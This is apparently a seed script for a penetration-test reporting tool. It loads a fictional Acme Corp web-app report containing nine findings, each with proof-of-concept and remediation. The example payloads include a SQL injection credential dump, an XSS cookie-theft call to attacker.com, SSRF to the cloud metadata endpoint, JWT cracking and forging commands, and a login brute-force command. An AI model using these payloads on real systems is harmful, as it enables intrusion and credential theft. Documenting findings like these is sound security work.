import { PrismaClient } from '@prisma/client'
const prisma = new PrismaClient()

async function main() {
  console.log('Seeding demo report...\n')

  // Get admin user
  const user = await prisma.user.findFirst()
  if (!user) throw new Error('No users found. Start the server first to create the default admin.')
  console.log(`✓ Using user: ${user.username}`)

  // Create report
  const report = await prisma.report.create({
    data: {
      title: 'Acme Corp — Web Application Penetration Test',
      clientName: 'Acme Corporation',
      status: 'draft',
      createdBy: user.id,
      metadata: JSON.stringify({
        fields: [
          { id: 1, name: 'Assessment Date', type: 'date', value: '2026-01-20' },
          { id: 2, name: 'Report Date', type: 'date', value: '2026-02-05' },
          { id: 3, name: 'Tester', type: 'text', value: 'Alex Chen, OSCP' },
          { id: 4, name: 'Classification', type: 'text', value: 'Confidential' },
          { id: 5, name: 'Version', type: 'text', value: '1.0' },
          { id: 6, name: 'Scope', type: 'text', value: 'app.acmecorp.com, api.acmecorp.com' },
        ]
      }),
    }
  })
  console.log(`✓ Report created: ${report.id}`)

  // Create sections
  const sectionsData = [
    {
      title: 'Executive Summary',
      content: `<p>Acme Corporation engaged NullReport Security to perform a penetration test against their customer-facing web application (<strong>app.acmecorp.com</strong>) and its supporting API (<strong>api.acmecorp.com</strong>). The assessment was conducted between January 20–31, 2026.</p><p>The application is a SaaS platform handling sensitive customer financial data including payment information, account balances, and personally identifiable information (PII). The assessment identified <strong>12 vulnerabilities</strong> across all severity levels:</p><ul><li><strong>2 Critical</strong> — Require immediate remediation</li><li><strong>3 High</strong> — Should be addressed within 7 days</li><li><strong>4 Medium</strong> — Should be addressed within 30 days</li><li><strong>2 Low</strong> — Should be addressed in the next release cycle</li><li><strong>1 Informational</strong> — Best practice recommendation</li></ul><p>The most severe findings involve a <strong>SQL injection</strong> in the reporting endpoint that allows full database extraction, and a <strong>broken access control</strong> flaw that permits any authenticated user to access other users' financial records by modifying account identifiers.</p><p>Overall, the application demonstrates solid security practices in areas such as TLS configuration and password policy enforcement. However, the critical and high-severity findings represent significant risk to data confidentiality and should be prioritized for immediate remediation.</p>`,
    },
    {
      title: 'Scope',
      content: `<p>The following targets were included in the scope of this engagement:</p><table><tbody><tr><th>Target</th><th>Type</th><th>Environment</th></tr><tr><td>app.acmecorp.com</td><td>Web Application</td><td>Production</td></tr><tr><td>api.acmecorp.com</td><td>REST API</td><td>Production</td></tr><tr><td>auth.acmecorp.com</td><td>OAuth Provider</td><td>Production</td></tr></tbody></table><p><strong>In-scope activities:</strong></p><ul><li>Authentication and session management testing</li><li>Authorization and access control testing</li><li>Input validation and injection testing</li><li>Business logic testing</li><li>API security testing</li><li>Client-side security testing</li></ul><p><strong>Out-of-scope:</strong></p><ul><li>Denial of Service (DoS) attacks</li><li>Physical security testing</li><li>Social engineering</li><li>Third-party integrations (Stripe, SendGrid)</li></ul>`,
    },
    {
      title: 'Methodology',
      content: `<p>The assessment followed a structured methodology based on industry-standard frameworks:</p><ul><li><strong>OWASP Testing Guide v4.2</strong> — Comprehensive web application security testing</li><li><strong>OWASP API Security Top 10 (2023)</strong> — API-specific vulnerability classes</li><li><strong>PTES (Penetration Testing Execution Standard)</strong> — Overall engagement framework</li></ul><p>Testing was performed in the following phases:</p><ol><li><strong>Reconnaissance</strong> — Subdomain enumeration, technology fingerprinting, endpoint discovery using tools such as Subfinder, httpx, and Burp Suite passive scanning.</li><li><strong>Mapping</strong> — Application workflow analysis, API endpoint cataloging, authentication flow review. All API endpoints were documented using captured OpenAPI specifications.</li><li><strong>Discovery</strong> — Automated vulnerability scanning (Burp Suite Pro, Nuclei) combined with manual testing for logic flaws, access control issues, and injection points.</li><li><strong>Exploitation</strong> — Controlled exploitation of discovered vulnerabilities to confirm impact and determine severity. All exploitation was performed with care to avoid data modification or service disruption.</li><li><strong>Reporting</strong> — Documentation of findings with proof-of-concept evidence, impact analysis, and actionable remediation guidance.</li></ol><p>Both authenticated (standard user, admin) and unauthenticated testing perspectives were used throughout the engagement.</p>`,
    },
    {
      title: 'Findings Summary',
      content: `<p>The following table summarizes all findings discovered during the assessment, ordered by severity:</p><table><tbody><tr><th>#</th><th>Finding</th><th>Severity</th><th>CVSS</th><th>Status</th></tr><tr><td>1</td><td>SQL Injection in Report Export</td><td>Critical</td><td>9.8</td><td>Open</td></tr><tr><td>2</td><td>Broken Access Control — IDOR on Account Data</td><td>Critical</td><td>9.1</td><td>Open</td></tr><tr><td>3</td><td>Stored XSS in User Profile Bio</td><td>High</td><td>8.1</td><td>Open</td></tr><tr><td>4</td><td>JWT Secret Brute-Forceable</td><td>High</td><td>7.5</td><td>Open</td></tr><tr><td>5</td><td>Server-Side Request Forgery via Webhook URL</td><td>High</td><td>7.2</td><td>Open</td></tr><tr><td>6</td><td>Missing Rate Limiting on Login</td><td>Medium</td><td>6.5</td><td>Open</td></tr><tr><td>7</td><td>Verbose Error Messages Expose Stack Traces</td><td>Medium</td><td>5.3</td><td>Open</td></tr><tr><td>8</td><td>CORS Misconfiguration</td><td>Medium</td><td>5.3</td><td>Open</td></tr><tr><td>9</td><td>Session Token Not Invalidated on Password Change</td><td>Medium</td><td>4.8</td><td>Open</td></tr></tbody></table>`,
    },
    {
      title: 'Recommendations',
      content: `<p>Based on the findings of this assessment, the following prioritized recommendations are provided:</p><h3>Immediate (Critical — within 48 hours)</h3><ol><li><strong>Parameterize all database queries</strong> — Replace string concatenation in SQL queries with parameterized statements or use the ORM's query builder exclusively. Focus on the <code>/api/reports/export</code> endpoint first.</li><li><strong>Implement server-side authorization checks</strong> — Every API endpoint that accesses user-specific resources must verify that the authenticated user owns the requested resource. Do not rely on client-side filtering.</li></ol><h3>Short-term (High — within 7 days)</h3><ol><li><strong>Sanitize user-generated HTML content</strong> — Implement a server-side HTML sanitizer (e.g., DOMPurify on the backend) for all user-supplied rich text fields.</li><li><strong>Rotate and strengthen JWT signing secret</strong> — Generate a cryptographically random secret of at least 256 bits. Consider migrating to RS256 asymmetric signing.</li><li><strong>Validate and restrict webhook URLs</strong> — Implement URL validation with an allowlist of permitted schemes and block internal/private IP ranges.</li></ol><h3>Medium-term (Medium — within 30 days)</h3><ol><li>Implement rate limiting on authentication endpoints (recommend: 5 attempts per minute per IP)</li><li>Configure proper error handling to suppress stack traces in production</li><li>Restrict CORS origins to explicit allowlisted domains</li><li>Invalidate all active sessions upon password change</li></ol>`,
    },
    {
      title: 'Appendix',
      content: `<h3>Tools Used</h3><table><tbody><tr><th>Tool</th><th>Purpose</th><th>Version</th></tr><tr><td>Burp Suite Professional</td><td>Web proxy, scanner, manual testing</td><td>2025.12</td></tr><tr><td>Nuclei</td><td>Automated vulnerability scanning</td><td>3.1.0</td></tr><tr><td>sqlmap</td><td>SQL injection exploitation</td><td>1.8</td></tr><tr><td>ffuf</td><td>Content discovery</td><td>2.1.0</td></tr><tr><td>jwt_tool</td><td>JWT analysis and attacks</td><td>2.2.7</td></tr><tr><td>httpx</td><td>HTTP probing and fingerprinting</td><td>1.6.0</td></tr></tbody></table><h3>Severity Rating Criteria</h3><p>Findings are rated using the Common Vulnerability Scoring System (CVSS) v3.1 base score, combined with contextual business impact assessment:</p><ul><li><strong>Critical (9.0–10.0)</strong> — Immediate exploitation possible with severe business impact</li><li><strong>High (7.0–8.9)</strong> — Exploitation likely with significant impact</li><li><strong>Medium (4.0–6.9)</strong> — Exploitation possible with moderate impact</li><li><strong>Low (0.1–3.9)</strong> — Exploitation difficult or impact minimal</li><li><strong>Informational (0.0)</strong> — Best practice recommendation, no direct exploit</li></ul>`,
    },
  ]

  for (let i = 0; i < sectionsData.length; i++) {
    await prisma.section.create({
      data: {
        title: sectionsData[i].title,
        content: sectionsData[i].content,
        order: i,
        reportId: report.id,
      }
    })
  }
  console.log(`✓ ${sectionsData.length} sections created`)

  // Create findings
  const findingsData = [
    {
      title: 'SQL Injection in Report Export Endpoint',
      severity: 'critical',
      cvssScore: '9.8',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
      content: {
        description: `<p>A SQL injection vulnerability was identified in the <code>/api/reports/export</code> endpoint. The <code>format</code> query parameter is concatenated directly into a SQL query without sanitization or parameterization.</p><p>This vulnerability allows an unauthenticated attacker to execute arbitrary SQL queries against the backend PostgreSQL database, enabling full data extraction, modification, or deletion.</p>`,
        details: `<p>The vulnerable endpoint accepts a <code>format</code> parameter that is used to determine the export type. The backend constructs the query as follows:</p><pre><code>const query = \`SELECT * FROM reports WHERE id = '\${reportId}' AND format = '\${req.query.format}'\`</code></pre><p><strong>Proof of Concept:</strong></p><pre><code>GET /api/reports/export?format=' UNION SELECT username,password,email,NULL,NULL FROM users-- HTTP/1.1\nHost: api.acmecorp.com</code></pre><p>This returned all user credentials from the database including bcrypt-hashed passwords. Further exploitation using <code>sqlmap</code> confirmed the ability to:</p><ul><li>Extract all database tables and contents</li><li>Read arbitrary files from the server filesystem via <code>pg_read_file()</code></li><li>Enumerate database users and permissions</li></ul>`,
        impact: `<p>Successful exploitation of this vulnerability allows an attacker to:</p><ul><li><strong>Extract all customer data</strong> — Including PII, financial records, and payment information for all users</li><li><strong>Obtain user credentials</strong> — Password hashes can be cracked offline, enabling account takeover</li><li><strong>Modify or delete data</strong> — INSERT, UPDATE, and DELETE operations are possible</li><li><strong>Potentially achieve remote code execution</strong> — Through PostgreSQL's <code>COPY</code> command or UDF creation</li></ul><p>Given the application handles financial data, this represents a severe data breach risk with regulatory implications (GDPR, PCI-DSS).</p>`,
        remediation: `<p>Replace all raw SQL queries with parameterized statements:</p><pre><code>const query = 'SELECT * FROM reports WHERE id = $1 AND format = $2'\nconst result = await db.query(query, [reportId, req.query.format])</code></pre><p>Additional recommendations:</p><ol><li>Use the Prisma ORM query builder exclusively — avoid raw SQL</li><li>Implement input validation on the <code>format</code> parameter to only accept known values</li><li>Apply the principle of least privilege to the database user</li><li>Enable PostgreSQL query logging to detect anomalous queries</li></ol>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Broken Access Control — IDOR on Account Data',
      severity: 'critical',
      cvssScore: '9.1',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
      content: {
        description: `<p>The API endpoint <code>/api/accounts/:id</code> does not verify that the authenticated user is authorized to access the requested account. Any authenticated user can retrieve or modify any other user's account data by changing the <code>id</code> parameter.</p>`,
        details: `<p>When authenticated as User A (ID: <code>acct_12345</code>), requests to other account IDs return full account details:</p><pre><code>GET /api/accounts/acct_67890 HTTP/1.1\nHost: api.acmecorp.com\nCookie: token=eyJhbG...\n\nResponse (200 OK):\n{\n  "id": "acct_67890",\n  "name": "Jane Smith",\n  "email": "jane@example.com",\n  "balance": 24500.00,\n  "ssn_last4": "7821",\n  "payment_methods": [...]\n}</code></pre><p>The same issue exists on <code>PUT /api/accounts/:id</code>, allowing account modification including email address changes (enabling account takeover via password reset).</p>`,
        impact: `<p>Any authenticated user can:</p><ul><li>Access all other users' personal and financial data</li><li>Modify other users' account details including email addresses</li><li>Chain with password reset to achieve full account takeover</li><li>Enumerate all valid account IDs via sequential access</li></ul>`,
        remediation: `<p>Implement server-side authorization checks on every endpoint that accesses user-specific resources:</p><pre><code>async function verifyOwnership(req, reply) {\n  const account = await getAccount(req.params.id)\n  if (account.userId !== req.user.id) {\n    return reply.code(403).send({ error: 'Access denied' })\n  }\n}</code></pre><p>Apply this pattern consistently across all resource endpoints.</p>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Stored Cross-Site Scripting in User Profile',
      severity: 'high',
      cvssScore: '8.1',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N',
      content: {
        description: `<p>The user profile biography field accepts arbitrary HTML that is rendered without sanitization on the public profile page and in admin dashboards. This allows an attacker to inject malicious JavaScript that executes in the context of other users' sessions.</p>`,
        details: `<p>Setting the profile bio to the following payload demonstrates the vulnerability:</p><pre><code>PUT /api/users/me/profile HTTP/1.1\nContent-Type: application/json\n\n{\n  "bio": "Security researcher &lt;img src=x onerror=fetch('https://attacker.com/steal?c='+document.cookie)&gt;"\n}</code></pre><p>When an admin views the user list or any user visits the attacker's public profile, the JavaScript executes and exfiltrates their session cookie.</p>`,
        impact: `<ul><li>Session hijacking of admin users viewing the user management dashboard</li><li>Credential theft via phishing overlays</li><li>Privilege escalation if admin session is stolen</li><li>Data exfiltration from the admin context</li></ul>`,
        remediation: `<p>Implement server-side HTML sanitization using a library such as DOMPurify:</p><pre><code>import DOMPurify from 'isomorphic-dompurify'\n\nconst cleanBio = DOMPurify.sanitize(req.body.bio, {\n  ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'a'],\n  ALLOWED_ATTR: ['href']\n})</code></pre><p>Additionally, set a strict Content Security Policy (CSP) header.</p>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Weak JWT Signing Secret',
      severity: 'high',
      cvssScore: '7.5',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
      content: {
        description: `<p>The JWT signing secret used by the application is a short, dictionary-based string that can be brute-forced using publicly available tools. Once obtained, an attacker can forge valid authentication tokens for any user, including administrators.</p>`,
        details: `<p>Using <code>jwt_tool</code> with a common secrets wordlist, the signing key was recovered in under 30 seconds:</p><pre><code>$ python3 jwt_tool.py &lt;captured_token&gt; -C -d /usr/share/wordlists/jwt-secrets.txt\n\n[+] SECRET FOUND: acmecorp2024!\n[+] Time elapsed: 23 seconds</code></pre><p>With the secret, arbitrary tokens can be forged:</p><pre><code>$ python3 jwt_tool.py &lt;token&gt; -S hs256 -p "acmecorp2024!" -I -pc "role" -pv "admin"</code></pre>`,
        impact: `<ul><li>Complete authentication bypass — forge tokens for any user</li><li>Privilege escalation to admin role</li><li>Persistent unauthorized access until secret is rotated</li></ul>`,
        remediation: `<p>Generate a cryptographically random secret of at least 256 bits:</p><pre><code>node -e "console.log(require('crypto').randomBytes(64).toString('hex'))"</code></pre><p>Store the secret in environment variables, never in source code. Consider migrating to RS256 asymmetric signing.</p>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Server-Side Request Forgery via Webhook Configuration',
      severity: 'high',
      cvssScore: '7.2',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N',
      content: {
        description: `<p>The webhook configuration feature allows users to specify a URL that the server will send HTTP requests to. There is no validation on the URL, allowing an attacker to make the server issue requests to internal services, cloud metadata endpoints, and private network resources.</p>`,
        details: `<p>By setting the webhook URL to internal addresses, sensitive information was retrieved:</p><pre><code>PUT /api/settings/webhook\n{ "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/" }\n\nResponse callback data:\n{\n  "AccessKeyId": "AKIAIOSFODNN7EXAMPLE",\n  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCY...",\n  "Token": "..."\n}</code></pre><p>AWS IAM credentials for the application's role were fully exposed.</p>`,
        impact: `<ul><li>Access to cloud infrastructure credentials (AWS IAM)</li><li>Internal network scanning and service enumeration</li><li>Access to internal services not exposed to the internet</li><li>Potential for lateral movement within the cloud environment</li></ul>`,
        remediation: `<p>Implement strict URL validation:</p><ul><li>Only allow <code>https://</code> scheme</li><li>Resolve the hostname and block private/internal IP ranges</li><li>Maintain an allowlist of permitted domains if possible</li><li>Use a dedicated outbound proxy for webhook requests</li></ul>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Missing Rate Limiting on Authentication Endpoints',
      severity: 'medium',
      cvssScore: '6.5',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N',
      content: {
        description: `<p>The login endpoint <code>/api/auth/login</code> does not implement any rate limiting or account lockout mechanism. This allows an attacker to perform unlimited brute-force attempts against user accounts.</p>`,
        details: `<p>Over 10,000 login attempts were made in under 60 seconds without any blocking or throttling:</p><pre><code>$ ffuf -w passwords.txt -u https://api.acmecorp.com/api/auth/login \\\n  -X POST -H "Content-Type: application/json" \\\n  -d '{"username":"admin","password":"FUZZ"}' \\\n  -fr "Invalid credentials" -rate 200\n\n[Status: 200] → password: Summer2025!</code></pre>`,
        impact: `<ul><li>Credential brute-forcing of user accounts</li><li>Credential stuffing attacks using breached password databases</li><li>Automated account compromise at scale</li></ul>`,
        remediation: `<p>Implement rate limiting at multiple levels:</p><ol><li>Application-level: 5 failed attempts per account per 15 minutes</li><li>IP-level: 20 failed attempts per IP per 15 minutes</li><li>Implement progressive delays after failed attempts</li><li>Add CAPTCHA challenge after 3 failed attempts</li></ol>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Verbose Error Messages Expose Stack Traces',
      severity: 'medium',
      cvssScore: '5.3',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
      content: {
        description: `<p>The application returns detailed error messages including full stack traces, file paths, and framework versions when unhandled exceptions occur. This information assists attackers in understanding the application's internal architecture.</p>`,
        details: `<p>Sending a malformed request produces verbose output:</p><pre><code>POST /api/reports/invalid-uuid/export HTTP/1.1\n\nResponse (500):\n{\n  "error": "PrismaClientKnownRequestError",\n  "message": "Invalid prisma.report.findUnique() invocation",\n  "stack": "Error at /app/node_modules/@prisma/client/runtime/...",\n  "meta": {\n    "prisma_version": "5.22.0",\n    "node_version": "20.11.0"\n  }\n}</code></pre>`,
        impact: `<ul><li>Reveals internal file paths, ORM version, and Node.js version</li><li>Aids in crafting targeted exploits against known framework vulnerabilities</li><li>Exposes database schema details through Prisma error messages</li></ul>`,
        remediation: `<p>Implement a global error handler that returns generic error messages in production:</p><pre><code>fastify.setErrorHandler((error, request, reply) => {\n  fastify.log.error(error)\n  reply.code(500).send({ error: 'Internal server error' })\n})</code></pre>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'CORS Misconfiguration Allows Credential Theft',
      severity: 'medium',
      cvssScore: '5.3',
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N',
      content: {
        description: `<p>The API reflects the <code>Origin</code> header in the <code>Access-Control-Allow-Origin</code> response header without validation, while also setting <code>Access-Control-Allow-Credentials: true</code>. This allows any website to make authenticated cross-origin requests to the API.</p>`,
        details: `<p>Requesting from an attacker-controlled origin:</p><pre><code>GET /api/accounts/me HTTP/1.1\nOrigin: https://evil.com\n\nAccess-Control-Allow-Origin: https://evil.com\nAccess-Control-Allow-Credentials: true</code></pre><p>An attacker can host a page that silently makes authenticated API requests and exfiltrates the response data.</p>`,
        impact: `<ul><li>Any website can make authenticated API requests on behalf of logged-in users</li><li>User data can be exfiltrated via malicious websites</li><li>Actions can be performed on behalf of users</li></ul>`,
        remediation: `<p>Explicitly allowlist trusted origins instead of reflecting the request origin:</p><pre><code>cors: {\n  origin: ['https://app.acmecorp.com'],\n  credentials: true\n}</code></pre>`,
        customFields: [],
        hiddenFields: [],
      },
    },
    {
      title: 'Sessions Not Invalidated on Password Change',
      severity: 'medium',
      cvssScore: '4.8',
      cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:N/A:N',
      content: {
        description: `<p>When a user changes their password, existing sessions (JWT tokens) remain valid until their natural expiration. If an account is compromised and the user changes their password, the attacker retains access through the previously issued token.</p>`,
        details: `<p>Steps to reproduce:</p><ol><li>Authenticate as User A — receive JWT token T1</li><li>Change password via <code>POST /api/auth/change-password</code></li><li>Use original token T1 to access <code>GET /api/accounts/me</code> — request succeeds</li></ol><p>Token T1 remained valid for its full 24-hour lifetime after the password change.</p>`,
        impact: `<ul><li>Compromised accounts cannot be fully secured by password change alone</li><li>Attacker retains access for up to 24 hours after password rotation</li><li>Undermines incident response procedures</li></ul>`,
        remediation: `<p>Implement token invalidation on password change:</p><ul><li>Maintain a server-side token blocklist (Redis) checked on each request</li><li>Alternatively, store a <code>tokenValidAfter</code> timestamp on the user record and reject tokens issued before it</li><li>Reduce JWT lifetime to 15 minutes with refresh token rotation</li></ul>`,
        customFields: [],
        hiddenFields: [],
      },
    },
  ]

  for (let i = 0; i < findingsData.length; i++) {
    const f = findingsData[i]
    await prisma.finding.create({
      data: {
        title: f.title,
        severity: f.severity,
        cvssScore: f.cvssScore,
        cvssVector: f.cvssVector,
        order: i,
        content: JSON.stringify(f.content),
        reportId: report.id,
      }
    })
  }
  console.log(`✓ ${findingsData.length} findings created`)

  console.log(`\nDone! Open the report in the UI to see it.`)
}

main()
  .catch(err => {
    console.error('Seed failed:', err.message)
    process.exit(1)
  })
  .finally(() => prisma.$disconnect())
